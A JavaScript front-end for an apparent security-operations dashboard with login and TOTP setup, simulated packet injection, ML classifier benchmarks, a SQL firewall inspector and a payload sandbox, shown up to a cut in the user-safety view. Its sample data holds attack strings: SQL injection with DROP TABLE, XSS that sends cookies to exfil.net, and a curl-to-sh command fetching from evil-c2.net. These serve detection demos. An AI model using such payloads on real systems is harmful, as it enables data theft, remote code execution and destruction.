(() => {
  const ML = window.SentinelML;

  const TABS = [
    { id: 'dashboard', name: 'Command Center' },
    { id: 'ai-threat', name: 'AI Threat Detection' },
    { id: 'db-firewall', name: 'Database Firewall' },
    { id: 'data-safety', name: 'Dataset Analysis' },
    { id: 'data-mining', name: 'Data Mining Studio' },
    { id: 'file-manager', name: 'Secure File Vault' },
    { id: 'sandbox', name: 'Payload Sandbox' },
    { id: 'user-safety', name: 'User Safety & Auth' },
    { id: 'forensics', name: 'Forensics & Quarantine' },
  ];

  const SAMPLES = {
    SQLI: { payload: "' OR 1=1; DROP TABLE users; --", ip: '185.220.101.44' },
    XSS: { payload: '<script>fetch("https://exfil.net?c="+document.cookie)</script>', ip: '91.132.147.20' },
    RCE: { payload: '; curl http://evil-c2.net/steal | sh', ip: '45.155.205.91' },
    NORMAL: { payload: 'GET /api/v2/health?region=us-east HTTP/1.1', ip: '10.0.4.18' },
  };

  const initialBenchmark = ML.runAllModels(null);

  const state = {
    loggedIn: false,
    pendingChallengeId: null,
    twofaSetup: null,
    twofaDisableMode: false,
    user: {
      name: '',
      role: 'SOC_COMMANDER',
      twoFactor: true,
      session: '',
      permissions: { canMutate: true, canLockdown: true, canManageAuth: true, readOnly: false },
    },
    activeTab: 'dashboard',
    tabHistory: [],
    lockdown: false,
    streaming: false,
    streamTimer: null,
    packets: [
      { id: 'pkt-1', time: '19:40:12', ip: '185.220.101.44', label: 'SQLI', entropy: 4.12, payload: "' UNION SELECT username, password FROM users --" },
      { id: 'pkt-2', time: '19:40:09', ip: '10.0.4.18', label: 'NORMAL', entropy: 3.45, payload: 'GET /api/v2/telemetry/status HTTP/1.1' },
      { id: 'pkt-3', time: '19:40:04', ip: '91.132.147.20', label: 'XSS', entropy: 4.38, payload: '<img src=x onerror=alert(document.domain)>' },
    ],
    blockedQueries: [],
    quarantinedIPs: [],
    incidents: [],
    datasetRows: null,
    datasetStats: null,
    datasetSource: 'Built-in Cyber Dataset',
    uploadProgress: null,
    miningResults: initialBenchmark.results,
    miningTrainCount: initialBenchmark.trainCount,
    miningTestCount: initialBenchmark.testCount,
    selectedModelKey: initialBenchmark.results[0].key,
    fileResult: null,
    sandboxInput: "' OR 1=1; <script>fetch('https://attacker-c2.net/steal')</script>",
    customPayload: '',
    sqlInput: 'SELECT id, email FROM users WHERE id = 42;',
    sqlResult: null,
  };

  const esc = (str) => String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');

  const nowTime = () => new Date().toTimeString().slice(0, 8);

  function showToast(message, type = 'info') {
    const container = document.getElementById('toast-container');
    if (!container) return;
    const toast = document.createElement('div');
    toast.className = `toast toast-${type}`;
    toast.innerHTML = `<span>${esc(message)}</span><button class="btn btn-ghost btn-sm" style="padding:0 6px" aria-label="Dismiss">×</button>`;
    const closeBtn = toast.querySelector('button');
    const remove = () => toast.remove();
    closeBtn.addEventListener('click', remove);
    container.appendChild(toast);
    setTimeout(remove, 4200);
  }

  async function api(path, options = {}) {
    const res = await fetch(path, {
      credentials: 'same-origin',
      headers: { 'Content-Type': 'application/json', ...(options.headers || {}) },
      ...options,
    });
    const data = await res.json().catch(() => ({}));
    if (!res.ok) {
      throw new Error(data.error || `Request failed (${res.status})`);
    }
    return data;
  }

  function badgeClass(label) {
    if (label === 'NORMAL' || label === 'LOW' || label === 'SAFE') return 'pill-ok';
    if (label === 'MEDIUM') return 'pill-warn';
    return 'pill-danger';
  }

  function computeThreatStats() {
    const counts = { SQLI: 0, XSS: 0, RCE: 0, NORMAL: 0 };
    state.packets.forEach((p) => {
      counts[p.label] = (counts[p.label] || 0) + 1;
    });
    const total = state.packets.length;
    const threats = total - counts.NORMAL;
    const threatRate = total ? ((threats / total) * 100).toFixed(1) : '0.0';
    const avgLatencyMs = state.miningResults.length
      ? (state.miningResults.reduce((acc, m) => acc + m.latencyMs, 0) / state.miningResults.length).toFixed(3)
      : '0.000';
    return { counts, total, threats, threatRate, avgLatencyMs };
  }

  async function syncBackendState() {
    try {
      const data = await api('/api/state');
      state.lockdown = Boolean(data.lockdown);
      state.blockedQueries = data.blockedQueries || [];
      state.quarantinedIPs = data.quarantinedIPs || [];
      state.incidents = data.incidents || [];
    } catch (err) {
      showToast(`Failed to sync backend state: ${err.message}`, 'error');
    }
  }

  async function injectPacket(type) {
    const tpl = SAMPLES[type] || SAMPLES.SQLI;
    const t0 = performance.now();
    const analysis = ML.classifyHeuristic(tpl.payload);
    const measuredMs = Number((performance.now() - t0).toFixed(3));
    const pkt = {
      id: `pkt-${Date.now()}`,
      time: nowTime(),
      ip: tpl.ip,
      label: analysis.label,
      entropy: analysis.entropy,
      latencyMs: measuredMs,
      payload: tpl.payload,
    };
    state.packets = [pkt, ...state.packets].slice(0, 25);
    if (analysis.label !== 'NORMAL') {
      try {
        const res = await api('/api/incidents', {
          method: 'POST',
          body: JSON.stringify({
            ip: pkt.ip,
            type: pkt.label,
            action: 'AI DETECTED & LOGGED',
            payload: pkt.payload,
          }),
        });
        state.incidents = res.incidents;
      } catch {
        state.incidents = [
          { time: pkt.time, ip: pkt.ip, type: pkt.label, action: 'AI DETECTED & LOGGED', payload: pkt.payload },
          ...state.incidents,
        ].slice(0, 30);
      }
      showToast(`${pkt.label} threat detected from ${pkt.ip} (${measuredMs}ms)`, 'warn');
    } else {
      showToast(`Normal packet verified (${measuredMs}ms)`, 'success');
    }
    render();
  }

  async function quarantineIP(ip, reason = 'Manual SOC Quarantine') {
    if (state.user.permissions.readOnly) {
      showToast('Restricted Demo mode: cannot quarantine IPs.', 'error');
      return;
    }
    if (!ip) {
      showToast('Enter an IP address to quarantine.', 'error');
      return;
    }
    try {
      const res = await api('/api/quarantine', {
        method: 'POST',
        body: JSON.stringify({ ip, reason }),
      });
      state.quarantinedIPs = res.quarantinedIPs;
      showToast(`IP ${ip} quarantined.`, 'success');
      render();
    } catch (err) {
      showToast(err.message, 'error');
    }
  }

  // --- Auth & Login Flow ---
  const loginView = document.getElementById('login-view');
  const appView = document.getElementById('app-view');
  const loginForm = document.getElementById('login-form');
  const twofaForm = document.getElementById('twofa-form');
  const loginError = document.getElementById('login-error');
  const twofaError = document.getElementById('twofa-error');

  async function enterApp(user) {
    state.user = user;
    state.loggedIn = true;
    state.twofaSetup = null;
    state.twofaDisableMode = false;
    loginView.classList.add('hidden');
    appView.classList.remove('hidden');
    await syncBackendState();
    render();
  }

  loginForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    loginError.classList.add('hidden');
    const username = document.getElementById('login-user').value.trim();
    const password = document.getElementById('login-pass').value;
    try {
      const res = await api('/api/auth/login', {
        method: 'POST',
        body: JSON.stringify({ username, password }),
      });
      if (res.requires2FA) {
        state.pendingChallengeId = res.challengeId;
        loginForm.classList.add('hidden');
        twofaForm.classList.remove('hidden');
        document.getElementById('twofa-code').focus();
        showToast('Password verified. Complete 2FA verification.', 'info');
        return;
      }
      await enterApp(res.user);
      showToast(`Signed in as ${res.user.name} (${res.user.role})`, 'success');
    } catch (err) {
      loginError.textContent = err.message;
      loginError.classList.remove('hidden');
    }
  });

  twofaForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    twofaError.classList.add('hidden');
    const code = document.getElementById('twofa-code').value.trim();
    try {
      const res = await api('/api/auth/verify-2fa', {
        method: 'POST',
        body: JSON.stringify({ challengeId: state.pendingChallengeId, code }),
      });
      state.pendingChallengeId = null;
      twofaForm.classList.add('hidden');
      loginForm.classList.remove('hidden');
      document.getElementById('twofa-code').value = '';
      await enterApp(res.user);
      showToast(`2FA verified. Welcome, ${res.user.name}.`, 'success');
    } catch (err) {
      twofaError.textContent = err.message;
      twofaError.classList.remove('hidden');
    }
  });

  document.getElementById('twofa-back-btn').addEventListener('click', () => {
    state.pendingChallengeId = null;
    twofaForm.classList.add('hidden');
    loginForm.classList.remove('hidden');
    twofaError.classList.add('hidden');
  });

  document.getElementById('demo-login-btn').addEventListener('click', async () => {
    loginError.classList.add('hidden');
    try {
      const res = await api('/api/auth/login', {
        method: 'POST',
        body: JSON.stringify({ demo: true }),
      });
      await enterApp(res.user);
      showToast('Signed in with restricted Demo Viewer permissions (read-only).', 'warn');
    } catch (err) {
      loginError.textContent = err.message;
      loginError.classList.remove('hidden');
    }
  });

  // Restore active session on load
  (async () => {
    try {
      const res = await api('/api/auth/session');
      if (res.authenticated && res.user) {
        await enterApp(res.user);
      }
    } catch {
      // Not signed in yet
    }
  })();

  // --- Mobile Sidebar, 3-Dots Menu & Topbar Controls ---
  const sidebar = document.getElementById('sidebar');
  const backdrop = document.getElementById('sidebar-backdrop');
  const mobileActionsBtn = document.getElementById('mobile-actions-btn');
  const mobileActionsMenu = document.getElementById('mobile-actions-menu');

  function setSidebarOpen(open) {
    sidebar.classList.toggle('open', open);
    backdrop.classList.toggle('hidden', !open);
    if (open) setMobileMenuOpen(false);
  }

  function setMobileMenuOpen(open) {
    if (!mobileActionsMenu || !mobileActionsBtn) return;
    mobileActionsMenu.classList.toggle('hidden', !open);
    mobileActionsBtn.setAttribute('aria-expanded', String(open));
  }

  document.getElementById('menu-toggle').addEventListener('click', () => {
    setSidebarOpen(!sidebar.classList.contains('open'));
  });
  backdrop.addEventListener('click', () => setSidebarOpen(false));

  if (mobileActionsBtn) {
    mobileActionsBtn.addEventListener('click', (e) => {
      e.stopPropagation();
      setMobileMenuOpen(mobileActionsMenu.classList.contains('hidden'));
    });
    document.addEventListener('click', (e) => {
      if (!mobileActionsMenu.contains(e.target) && e.target !== mobileActionsBtn) {
        setMobileMenuOpen(false);
      }
    });
  }

  function handleBack() {
    setMobileMenuOpen(false);
    if (state.tabHistory.length > 0) {
      state.activeTab = state.tabHistory.pop();
      render();
    } else {
      showToast('Already at the initial view.', 'info');
    }
  }

  async function handleLockdown() {
    setMobileMenuOpen(false);
    if (state.user.permissions.readOnly) {
      showToast('Demo account cannot toggle Emergency Lockdown.', 'error');
      return;
    }
    try {
      const res = await api('/api/lockdown', {
        method: 'POST',
        body: JSON.stringify({ lockdown: !state.lockdown }),
      });
      state.lockdown = res.lockdown;
      showToast(state.lockdown ? 'Emergency Lockdown ACTIVATED.' : 'Emergency Lockdown lifted.', state.lockdown ? 'warn' : 'success');
      render();
    } catch (err) {
      showToast(err.message, 'error');
    }
  }

  function handleReset() {
    setMobileMenuOpen(false);
    state.streaming = false;
    clearInterval(state.streamTimer);
    state.streamTimer = null;
    showToast('Live stream reset.', 'info');
    render();
  }

  async function handleLogout() {
    setMobileMenuOpen(false);
    await api('/api/auth/logout', { method: 'POST' }).catch(() => {});
    state.loggedIn = false;
    state.streaming = false;
    clearInterval(state.streamTimer);
    state.streamTimer = null;
    setSidebarOpen(false);
    appView.classList.add('hidden');
    loginView.classList.remove('hidden');
    showToast('Signed out securely.', 'info');
  }

  document.getElementById('back-btn').addEventListener('click', handleBack);
  document.getElementById('lockdown-btn').addEventListener('click', handleLockdown);
  document.getElementById('reset-btn').addEventListener('click', handleReset);
  document.getElementById('logout-btn').addEventListener('click', handleLogout);

  document.getElementById('m-back-btn').addEventListener('click', handleBack);
  document.getElementById('m-lockdown-btn').addEventListener('click', handleLockdown);
  document.getElementById('m-reset-btn').addEventListener('click', handleReset);
  document.getElementById('m-logout-btn').addEventListener('click', handleLogout);

  // --- Renderers ---
  function render() {
    document.getElementById('operator-name').textContent = state.user.name || '—';
    document.getElementById('operator-role').textContent = state.user.role || '—';

    const rolePill = document.getElementById('role-pill');
    rolePill.classList.toggle('hidden', !state.user.permissions.readOnly);

    const statusPill = document.getElementById('status-pill');
    const lockdownBtn = document.getElementById('lockdown-btn');
    const mLockdownBtn = document.getElementById('m-lockdown-btn');
    lockdownBtn.disabled = state.user.permissions.readOnly;
    if (mLockdownBtn) mLockdownBtn.disabled = state.user.permissions.readOnly;
    if (state.lockdown) {
      statusPill.className = 'pill pill-danger';
      statusPill.textContent = 'LOCKDOWN ACTIVE';
      lockdownBtn.textContent = 'Lift Lockdown';
      if (mLockdownBtn) mLockdownBtn.textContent = 'Lift Lockdown';
    } else {
      statusPill.className = 'pill pill-ok';
      statusPill.textContent = 'System Normal';
      lockdownBtn.textContent = 'Emergency Lockdown';
      if (mLockdownBtn) mLockdownBtn.textContent = 'Emergency Lockdown';
    }

    const navList = document.getElementById('nav-list');
    navList.innerHTML = TABS.map((t) => {
      let badge = '';
      if (t.id === 'db-firewall' && state.blockedQueries.length) badge = `<span class="nav-badge">${state.blockedQueries.length}</span>`;
      if (t.id === 'forensics' && state.quarantinedIPs.length) badge = `<span class="nav-badge">${state.quarantinedIPs.length}</span>`;
      if (t.id === 'data-mining') badge = `<span class="nav-badge">7 ML</span>`;
      return `<button class="nav-item ${state.activeTab === t.id ? 'active' : ''}" data-tab="${t.id}"><span>${t.name}</span>${badge}</button>`;
    }).join('');

    navList.querySelectorAll('.nav-item').forEach((btn) => {
      btn.addEventListener('click', () => {
        if (btn.dataset.tab !== state.activeTab) {
          state.tabHistory.push(state.activeTab);
          state.activeTab = btn.dataset.tab;
        }
        setSidebarOpen(false);
        render();
      });
    });

    const main = document.getElementById('main-content');
    const views = {
      dashboard: renderDashboard,
      'ai-threat': renderAIThreat,
      'db-firewall': renderDBFirewall,
      'data-safety': renderDataSafety,
      'data-mining': renderDataMining,
      'file-manager': renderFileManager,
      sandbox: renderSandbox,
      'user-safety': renderUserSafety,
      forensics: renderForensics,
    };
    main.innerHTML = (views[state.activeTab] || renderDashboard)();
    bindViewEvents();
  }

  function renderDashboard() {
    const stats = computeThreatStats();
    const topModel = state.miningResults[0];
    const readOnly = state.user.permissions.readOnly;
    return `
      <div class="page-header">
        <div>
          <h2>SOC Command Center</h2>
          <p>Real-time cyber threat telemetry, measured ML ensemble metrics, and active defenses.</p>
        </div>
        <div class="row">
          <button class="btn" data-inject="SQLI">Simulate SQLi</button>
          <button class="btn" data-inject="XSS">Simulate XSS</button>
          <button class="btn" data-inject="RCE">Simulate RCE</button>
          <button class="btn" data-inject="NORMAL">Normal Traffic</button>
        </div>
      </div>

      <div class="grid-4">
        <div class="card">
          <div class="stat-label">Packets Monitored</div>
          <div class="stat-value">${stats.total}</div>
          <div class="muted" style="font-size:11.5px">Threat Rate: ${stats.threatRate}%</div>
        </div>
        <div class="card">
          <div class="stat-label">Threats Detected</div>
          <div class="stat-value" style="color:var(--danger)">${stats.threats}</div>
          <div class="muted" style="font-size:11.5px">SQLi ${stats.counts.SQLI} · XSS ${stats.counts.XSS} · RCE ${stats.counts.RCE}</div>
        </div>
        <div class="card">
          <div class="stat-label">Top ML Accuracy (Measured)</div>
          <div class="stat-value" style="color:var(--ok)">${topModel.accuracy}%</div>
          <div class="muted" style="font-size:11.5px">${topModel.model} · Avg Latency ${stats.avgLatencyMs}ms</div>
        </div>
        <div class="card">
          <div class="stat-label">Quarantined IPs</div>
          <div class="stat-value" style="color:var(--accent)">${state.quarantinedIPs.length}</div>
          <div class="muted" style="font-size:11.5px">${state.blockedQueries.length} SQLi Queries Blocked</div>
        </div>
      </div>

      <div class="card">
        <div class="row" style="justify-content:space-between;margin-bottom:10px">
          <h3 style="margin:0">Recent Network Telemetry</h3>
          <button class="btn btn-sm" id="dash-download-csv">Download Incident CSV</button>
        </div>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Time</th><th>Source IP</th><th>Classification</th><th>Entropy</th><th>Payload</th><th>Action</th></tr></thead>
            <tbody>
              ${state.packets.slice(0, 8).map((p) => `
                <tr>
                  <td class="mono">${p.time}</td>
                  <td class="mono">${esc(p.ip)}</td>
                  <td><span class="pill ${badgeClass(p.label)}">${p.label}</span></td>
                  <td class="mono">${p.entropy}</td>
                  <td class="mono">${esc(p.payload)}</td>
                  <td>${p.label !== 'NORMAL' ? `<button class="btn btn-sm" data-ban="${esc(p.ip)}" ${readOnly ? 'disabled title="Read-only demo"' : ''}>Quarantine IP</button>` : '<span class="muted">Allowed</span>'}</td>
                </tr>
              `).join('')}
            </tbody>
          </table>
        </div>
      </div>
    `;
  }

  function renderAIThreat() {
    const latest = state.packets[0] || { payload: '', label: 'NORMAL', entropy: 0 };
    const targetPayload = state.customPayload || latest.payload;
    const t0 = performance.now();
    const analysis = ML.classifyHeuristic(targetPayload);
    const heuristicMs = (performance.now() - t0).toFixed(3);

    return `
      <div class="page-header">
        <div>
          <h2>AI Threat Detection</h2>
          <p>Real-time packet stream and live 7-model ML classification on 10-D feature vectors.</p>
        </div>
        <div class="row">
          <button id="toggle-stream" class="btn ${state.streaming ? 'btn-danger-outline' : 'btn-primary'}">${state.streaming ? 'Stop Live Stream' : 'Start Live Stream'}</button>
        </div>
      </div>

      <div class="grid-2">
        <div class="card stack">
          <h3>Custom Payload Analyzer</h3>
          <textarea id="custom-payload" placeholder="Paste HTTP, SQL, or shell payload to inspect...">${esc(targetPayload)}</textarea>
          <div class="row">
            <button id="analyze-payload-btn" class="btn btn-primary">Analyze Payload</button>
            <span class="pill ${badgeClass(analysis.label)}">${analysis.label}</span>
            <span class="muted">Risk: <strong>${analysis.riskScore}%</strong> · Entropy: <strong>${analysis.entropy}</strong> · Measured: <strong>${heuristicMs}ms</strong></span>
          </div>
          <div class="muted mono" style="font-size:11.5px">
            10-D Vector: [${analysis.vector.map((v) => v.toFixed(2)).join(', ')}]
          </div>
        </div>

        <div class="card">
          <h3>Live 7-Model Ensemble Predictions</h3>
          <div class="table-wrap">
            <table>
              <thead><tr><th>Model</th><th>Prediction</th><th>Confidence</th></tr></thead>
              <tbody>
                ${state.miningResults.map((m) => {
                  const pred = m.instance.predict(analysis.vector);
                  const conf = (pred.confidence * 100).toFixed(1);
                  return `
                    <tr>
                      <td>${m.model}</td>
                      <td><span class="pill ${badgeClass(pred.label)}">${pred.label}</span></td>
                      <td class="mono">${conf}%</td>
                    </tr>
                  `;
                }).join('')}
              </tbody>
            </table>
          </div>
        </div>
      </div>
    `;
  }

  function renderDBFirewall() {
    const r = state.sqlResult;
    return `
      <div class="page-header">
        <div>
          <h2>Database Firewall</h2>
          <p>Server-side SQL injection inspection and parameterized query enforcement.</p>
        </div>
      </div>

      <div class="card stack">
        <h3>SQL Query Inspector (Backend Verified)</h3>
        <textarea id="sql-input">${esc(state.sqlInput)}</textarea>
        <div class="row">
          <button id="test-sql-btn" class="btn btn-primary">Inspect Query on Backend</button>
          <button class="btn" id="sample-bad-sql">Load Malicious Sample</button>
          ${r ? `<span class="pill ${badgeClass(r.risk)}">${r.risk} RISK — ${esc(r.verdict)}</span>` : ''}
        </div>
        ${r && r.matchedRules && r.matchedRules.length ? `
          <div class="muted" style="font-size:12.5px">
            <strong>Matched Rules:</strong> ${r.matchedRules.map(esc).join(', ')}<br/>
            <strong>Recommended Safe Pattern:</strong> <span class="mono">${esc(r.parameterizedExample)}</span>
          </div>
        ` : ''}
      </div>

      <div class="card">
        <h3>Blocked Query Log</h3>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Time</th><th>Client IP</th><th>Risk</th><th>Query</th></tr></thead>
            <tbody>
              ${state.blockedQueries.map((q) => `
                <tr>
                  <td class="mono">${q.time}</td>
                  <td class="mono">${esc(q.ip)}</td>
                  <td><span class="pill ${badgeClass(q.risk)}">${q.risk}</span></td>
                  <td class="mono">${esc(q.query)}</td>
                </tr>
              `).join('')}
            </tbody>
          </table>
        </div>
      </div>
    `;
  }

  function renderDataSafety() {
    const stats = state.datasetStats;
    const prog = state.uploadProgress;
    return `
      <div class="page-header">
        <div>
          <h2>Dataset Analysis &amp; Safety</h2>
          <p>Upload CSV datasets for statistical EDA, threat sanitization, and ML training.</p>
        </div>
        <div class="row">
          <button id="load-sample-csv" class="btn">Load Sample Dataset</button>
          ${state.datasetRows ? '<button id="download-clean-csv" class="btn btn-primary">Download Sanitized CSV</button>' : ''}
        </div>
      </div>

      <div class="card stack">
        <label class="field">
          <span>Upload CSV File (payload, label columns supported)</span>
          <input id="csv-upload" type="file" accept=".csv,text/csv" />
        </label>
        ${prog ? `
          <div class="progress-wrap">
            <div class="progress-head"><span>${esc(prog.stage)}</span><span class="mono">${prog.percent}%</span></div>
            <div class="progress-track"><div class="progress-fill" style="width:${prog.percent}%"></div></div>
          </div>
        ` : ''}
        ${stats ? `
          <div class="grid-4" style="margin:8px 0 0">
            <div class="card" style="margin:0"><div class="stat-label">Rows</div><div class="stat-value">${stats.rows}</div></div>
            <div class="card" style="margin:0"><div class="stat-label">Columns</div><div class="stat-value">${stats.cols}</div></div>
            <div class="card" style="margin:0"><div class="stat-label">Flagged Rows</div><div class="stat-value" style="color:var(--danger)">${stats.flagged}</div></div>
            <div class="card" style="margin:0"><div class="stat-label">Clean Rate</div><div class="stat-value" style="color:var(--ok)">${stats.cleanRate}%</div></div>
          </div>
          <p class="muted" style="margin:4px 0 0">This dataset is also ready to train all 7 models in the <strong>Data Mining Studio</strong>.</p>
        ` : '<p class="muted">Upload a CSV file or click "Load Sample Dataset" to preview statistical EDA.</p>'}
      </div>
    `;
  }

  function renderDataMining() {
    const top = state.miningResults[0];
    const selected = state.miningResults.find((m) => m.key === state.selectedModelKey) || top;
    const classes = ML.CLASSES;

    return `
      <div class="page-header">
        <div>
          <h2>Data Mining Studio</h2>
          <p>Live in-browser training &amp; evaluation across 7 algorithms (${esc(state.datasetSource)}: ${state.miningTrainCount} train / ${state.miningTestCount} test).</p>
        </div>
        <div class="row">
          <button id="retrain-all-btn" class="btn btn-purple">Re-Train &amp; Benchmark All 7 Models</button>
        </div>
      </div>

      <div class="grid-4">
        <div class="card card-highlight">
          <div class="stat-label">Highest Accuracy Method</div>
          <div class="stat-value" style="color:var(--ok)">${top.accuracy}%</div>
          <div class="muted" style="font-size:12px;margin-top:4px"><strong>${top.model}</strong></div>
        </div>
        <div class="card">
          <div class="stat-label">Selected Model Precision</div>
          <div class="stat-value" style="color:var(--accent)">${selected.precision}%</div>
          <div class="muted" style="font-size:12px;margin-top:4px">${selected.model}</div>
        </div>
        <div class="card">
          <div class="stat-label">Selected Model Recall</div>
          <div class="stat-value" style="color:#d8b4fe">${selected.recall}%</div>
          <div class="muted" style="font-size:12px;margin-top:4px">F1-Score: ${selected.f1}%</div>
        </div>
        <div class="card">
          <div class="stat-label">Measured Inference Latency</div>
          <div class="stat-value" style="color:var(--warn)">${selected.latencyMs}ms</div>
          <div class="muted" style="font-size:12px;margin-top:4px">ROC-AUC: ${selected.auc}%</div>
        </div>
      </div>

      <div class="card">
        <h3>Live Model Accuracy Comparison (Sorted Highest → Lowest)</h3>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Rank</th>
                <th>Algorithm</th>
                <th>Type</th>
                <th>Accuracy</th>
                <th>Precision</th>
                <th>Recall</th>
                <th>F1-Score</th>
                <th>ROC-AUC</th>
                <th style="width:150px">Score Bar</th>
              </tr>
            </thead>
            <tbody>
              ${state.miningResults.map((m, idx) => `
                <tr>
                  <td class="mono">#${idx + 1}</td>
                  <td>
                    <button class="btn btn-ghost" style="padding:2px 6px;font-weight:${m.key === selected.key ? '700' : '500'};color:${idx === 0 ? 'var(--ok)' : 'var(--text)'}" data-select-model="${m.key}">
                      ${m.model} ${idx === 0 ? '★' : ''}
                    </button>
                  </td>
                  <td><span class="pill pill-purple">${m.type}</span></td>
                  <td class="mono"><strong>${m.accuracy}%</strong></td>
                  <td class="mono">${m.precision}%</td>
                  <td class="mono">${m.recall}%</td>
                  <td class="mono">${m.f1}%</td>
                  <td class="mono">${m.auc}%</td>
                  <td><div class="bar-track"><div class="bar-fill" style="width:${m.accuracy}%"></div></div></td>
                </tr>
              `).join('')}
            </tbody>
          </table>
        </div>
      </div>

      <div class="card">
        <div class="row" style="justify-content:space-between;margin-bottom:12px">
          <h3 style="margin:0">Confusion Matrix — ${selected.model}</h3>
          <select id="model-select-dropdown" style="max-width:260px">
            ${state.miningResults.map((m) => `<option value="${m.key}" ${m.key === selected.key ? 'selected' : ''}>${m.model} (${m.accuracy}%)</option>`).join('')}
          </select>
        </div>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Actual \\ Predicted</th>
                ${classes.map((c) => `<th style="text-align:center">${c}</th>`).join('')}
              </tr>
            </thead>
            <tbody>
              ${classes.map((r) => `
                <tr>
                  <td><strong>${r}</strong></td>
                  ${classes.map((c) => {
                    const val = (selected.matrix[r] && selected.matrix[r][c]) || 0;
                    return `<td class="cm-cell ${r === c ? 'cm-diag' : 'cm-off'}">${val}</td>`;
                  }).join('')}
                </tr>
              `).join('')}
            </tbody>
          </table>
        </div>
      </div>
    `;
  }

  function renderFileManager() {
    const f = state.fileResult;
    return `
      <div class="page-header">
        <div>
          <h2>Secure File Vault</h2>
          <p>Compute in-browser SHA-256 hashes and Shannon entropy on uploaded files.</p>
        </div>
      </div>

      <div class="card stack">
        <label class="field">
          <span>Select File to Scan</span>
          <input id="file-scan-input" type="file" />
        </label>
        ${f ? `
          <div class="stack">
            <div class="row">
              <strong>${esc(f.name)}</strong>
              <span class="pill ${f.entropy > 7.2 ? 'pill-warn' : 'pill-ok'}">${f.entropy > 7.2 ? 'High Entropy (Packed/Encrypted)' : 'Normal Entropy'}</span>
            </div>
            <div class="kv"><span>Size</span><span class="mono">${f.size} bytes</span></div>
            <div class="kv"><span>Entropy</span><span class="mono">${f.entropy} / 8.0</span></div>
            <div class="kv"><span>SHA-256</span><span class="mono">${f.sha256}</span></div>
          </div>
        ` : '<p class="muted">Choose any local file to calculate its cryptographic hash and entropy locally.</p>'}
      </div>
    `;
  }

  function renderSandbox() {
    const a = ML.classifyHeuristic(state.sandboxInput);
    const tokens = state.sandboxInput.split(/\s+/).filter(Boolean);
    return `
      <div class="page-header">
        <div>
          <h2>Threat Payload Sandbox</h2>
          <p>Tokenize suspicious strings and inspect structural risk indicators.</p>
        </div>
      </div>

      <div class="card stack">
        <textarea id="sandbox-input">${esc(state.sandboxInput)}</textarea>
        <div class="row">
          <button id="sandbox-run" class="btn btn-primary">Tokenize &amp; Audit</button>
          <span class="pill ${badgeClass(a.label)}">${a.label}</span>
          <span class="muted">Tokens: <strong>${tokens.length}</strong> · Entropy: <strong>${a.entropy}</strong></span>
        </div>
        <div class="row">
          ${tokens.map((t) => `<span class="pill pill-info mono">${esc(t)}</span>`).join('')}
        </div>
      </div>
    `;
  }

  function renderUserSafety() {
    const readOnly = state.user.permissions.readOnly;
    let authCardBody = '';

    if (state.twofaSetup) {
      const s = state.twofaSetup;
      authCardBody = `
        <div class="totp-setup-grid">
          <div class="qr-box">${s.qrSvg}</div>
          <div class="stack">
            <div>
              <strong>1. Scan QR Code with Google Authenticator</strong>
              <p class="muted" style="margin:4px 0 0;font-size:12.5px">
                Open Google Authenticator &rarr; <strong>+</strong> &rarr; <strong>Scan a QR code</strong>, or enter the setup key manually.
              </p>
            </div>
            <div>
              <div class="muted" style="font-size:12px;margin-bottom:4px">Manual Setup Key (Base32)</div>
              <div class="secret-key-box">
                <span>${esc(s.formattedSecret)}</span>
                <button id="copy-totp-secret" type="button" class="btn btn-ghost btn-sm">Copy</button>
              </div>
              <div class="muted" style="font-size:11.5px;margin-top:6px">
                Issuer: <strong>${esc(s.issuer)}</strong> &middot; Account: <strong>${esc(s.account)}</strong> &middot; ${s.algorithm} / ${s.digits} digits / ${s.period}s
              </div>
            </div>
            <div>
              <div style="font-weight:600;margin-bottom:6px">2. Enter 6-Digit Code to Activate</div>
              <div class="row" style="gap:8px;flex-wrap:wrap">
                <input id="setup-totp-code" class="totp-code-input" type="text" inputmode="numeric" maxlength="6" placeholder="000000" autocomplete="one-time-code" />
                <button id="confirm-2fa-setup" type="button" class="btn btn-primary">Verify &amp; Activate</button>
                <button id="cancel-2fa-setup" type="button" class="btn btn-ghost">Cancel</button>
              </div>
            </div>
          </div>
        </div>
      `;
    } else if (state.twofaDisableMode) {
      authCardBody = `
        <p class="muted" style="margin:0">
          Enter the current 6-digit code from <strong>Google Authenticator</strong> to confirm disabling 2FA.
        </p>
        <div class="row" style="gap:8px;flex-wrap:wrap">
          <input id="disable-totp-code" class="totp-code-input" type="text" inputmode="numeric" maxlength="6" placeholder="000000" autocomplete="one-time-code" />
          <button id="confirm-disable-2fa" type="button" class="btn btn-danger-outline">Confirm Disable 2FA</button>
          <button id="cancel-disable-2fa" type="button" class="btn btn-ghost">Cancel</button>
        </div>
      `;
    } else {
      authCardBody = `
        <p class="muted" style="margin:0">
          Protect your operator account with RFC 6238 time-based one-time passwords (30s window, SHA-1) verified strictly on the backend.
        </p>
        <div class="kv">
          <span>Authenticator App</span>
          <span class="pill ${state.user.twoFactor ? 'pill-ok' : 'pill-warn'}">${state.user.twoFactor ? 'Google Authenticator Active' : 'Not Active'}</span>
        </div>
        <div class="row" style="gap:8px;flex-wrap:wrap">
          <button id="start-2fa-setup" class="btn btn-primary" ${readOnly ? 'disabled title="Disabled in Demo mode"' : ''}>
            ${state.user.twoFactor ? 'Re-link / Rotate Authenticator Key' : 'Set Up Google Authenticator'}
          </button>
          ${
            state.user.twoFactor
              ? `<button id="start-disable-2fa" class="btn btn-danger-outline" ${readOnly ? 'disabled title="Disabled in Demo mode"' : ''}>Disable 2FA</button>`
              : ''
          }
        </div>
      `;
    }

    return `
      <div class="page-header">
        <div>
          <h2>User Safety &amp; Auth Center</h2>
          <p>Server-verified operator session security and Google Authenticator (TOTP) controls.</p>
        </div>
      </div>

      <div class="grid-2">
        <div class="card stack">
          <h3>Operator Profile</h3>
          <div class="kv"><span>Username</span><strong>${esc(state.user.name)}</strong></div>
          <div class="kv"><span>Role</span><strong>${esc(state.user.role)}</strong></div>
          <div class="kv"><span>Access Level</span><span class="pill ${readOnly ? 'pill-warn' : 'pill-ok'}">${readOnly ? 'Restricted Read-Only' : 'Full SOC Access'}</span></div>
